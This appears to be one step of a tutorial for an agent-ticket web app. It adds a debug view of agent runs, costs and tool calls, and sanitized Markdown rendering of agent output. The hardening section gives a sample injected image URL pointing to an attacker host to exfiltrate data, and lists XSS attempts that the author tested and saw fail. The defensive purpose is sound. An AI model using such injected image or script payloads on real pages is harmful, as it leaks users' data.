# Step 06: observe

You can now see what happened underneath a ticket, and the conversation is easier to read.

**The ticket drawer has two tabs.** Conversation is what was there before, now with Markdown rendered. Debug shows:

- **Summary:** number of agent runs, total cost, tokens, tool calls, and the time from the first status to the last.
- **Runs:** one row per agent run (spec, plan, build, each fix, each review), with tier, effort and model, turns, tokens (in, out, cache), its own cost and its time. Open a row to see what the run could use: its session (new or resumed), tools, skills, slash commands and MCP servers.
- **Timeline:** every status the ticket passed through, when, and for how long.
- **Tool calls:** a count per tool, then each call with its input, how it was allowed, how long it took and what it returned. A call is allowed in one of three ways:
  - by a rule (`permissions.ts`);
  - by asking you, which shows whether you approved or denied it;
  - without asking, because the SDK allows tools like Read on its own.
- **Commands run:** the agent's shell commands, plus the checks the server ran.
- **Skills used.**

| Piece | Where |
|---|---|
| Tool results (`tool_result` items, cut at 8,000 characters), how each call was allowed, one `run` item per run | `src/agent.ts`: `toItems`, `decisions`, `runMeta` |
| The status timeline (migration 7, `status_log`), written in the one place statuses change | `src/store.ts`: `updateTicket`, `markInterrupted`, `listStatusLog` |
| The timeline sent with a ticket; the two libraries served | `src/server.ts` |
| The tabs, the Debug panel, `md()` | `public/app.js`, `public/index.html` (moved to `public/js/debug.js`, `public/js/markdown.js` and `public/css/` in [06c](06c-slices.md)) |

## Where the numbers come from

The SDK starts each run with an `init` message: the session, model, tools, skills, slash commands and MCP servers. It ends each run with a `result` message: turns, tokens, duration and cost. The runner writes a `run` item when `init` arrives and overwrites the same item, by id, at `result`. So a run that is still going shows its setup and no numbers yet.

**Cost per run takes a subtraction.** `total_cost_usd` covers the whole session, earlier turns included, and fix runs resume the build's session. So a run's own cost is the session's total now minus what that session had cost before the run. Step 03e worked this out for the ticket total; the test here checks a resumed run shows $0.03, not $0.08.

`canUseTool` receives each call's `toolUseID`. The tool's result later arrives in a `user` message as a `tool_result` block with the same id. That is how a result is matched to its call and to how the call was allowed. In Kotlin terms, it's a `Map<String, Decision>` filled by one callback and read when the matching event arrives.

## Decisions

Yours:
- **Markdown with a library**, marked and DOMPurify, not a renderer of our own.
- **In the Debug tab:** tool calls in full, per-run stats, the timeline, and skills and commands.

Mine:

- **The page's one exception to "agent text is never HTML."** Since step 01, agent text is only ever set as text, because this page can approve shell commands. `md()` is the exception, and it is narrow:
  - **Formatting only.** DOMPurify keeps a list of formatting tags: paragraphs, headings, lists, code, quotes, tables, links. Everything else goes, including `<script>`, `on…` attributes and `<img>`.
  - **No images.** An image loads its URL as soon as it renders, so an injected `![x](https://attacker/?data=…)` could send data out without a click. The page's Content-Security-Policy blocks remote images too.
  - **Links only to `https://`,** opened in a new tab with `noopener noreferrer`. A `javascript:` link keeps its text but loses its target.
  - **The cleaned result comes back as DOM nodes** (`RETURN_DOM_FRAGMENT`), so the page never assigns HTML text itself.
- **The libraries are served from `node_modules`**, not a CDN. The page's policy allows scripts from its own origin only, and the lab works offline. `npm audit` covers them like the server's own dependencies.
- **Text being written live stays plain.** It turns into Markdown once the message is complete. Rendering half a code block on every token would make the text jump.
- **Tool results are cut at 8,000 characters.** One Read of a large file would otherwise fill the database.
- **The timeline is written in the store**, in `updateTicket`, where every status change already passes. That covers changes from the runner, the shipper and the server. A restart's `interrupted` is logged too.
- **No raw SDK messages.** You left that option out. Tool inputs and results plus the run stats cover most of what they would show.

## Tried for real

- **Unit tests:**
  - a fake run records one run item with its tools, skills, slash commands, turns, time, cost and tokens;
  - each tool result gets the right label ("not asked", "asked you: denied"), and a long one is cut;
  - a resumed run shows its own cost;
  - the timeline records each change once, a restart included.
- **In the browser,** on a scratch ticket with test items added to its database:
  - headings, lists, a table, a code block and links rendered;
  - injection attempts failed: an `<img onerror>`, a `<script>`, a `javascript:` link, a tracking image and an `onclick` link. Afterwards there was no image, no script, no `on…` attribute anywhere in the conversation, and the page title was unchanged;
  - the Debug tab showed the run, the timeline and the tool calls, with their timing and how each was allowed.

No real agent run has filled the Debug tab yet. Tickets from before this step show their tool calls marked as "not recorded".

## What it doesn't do

- **Compare tickets or models.** That's step 06b (evals).
- **Show subagents' calls separately.** Nothing here starts subagents yet.
- **Record raw SDK messages,** or the reasoning behind a denied call beyond the denial itself.

## Exercise

1. The `run` item shows tokens and cost for a whole run. Sketch a per-turn view. Which SDK message would you use, and what would it cost in storage?
2. DOMPurify's allowed tags are a decision about trust. What would you need to change, and what could go wrong, to show images the agent took as screenshots (files in the worktree)?
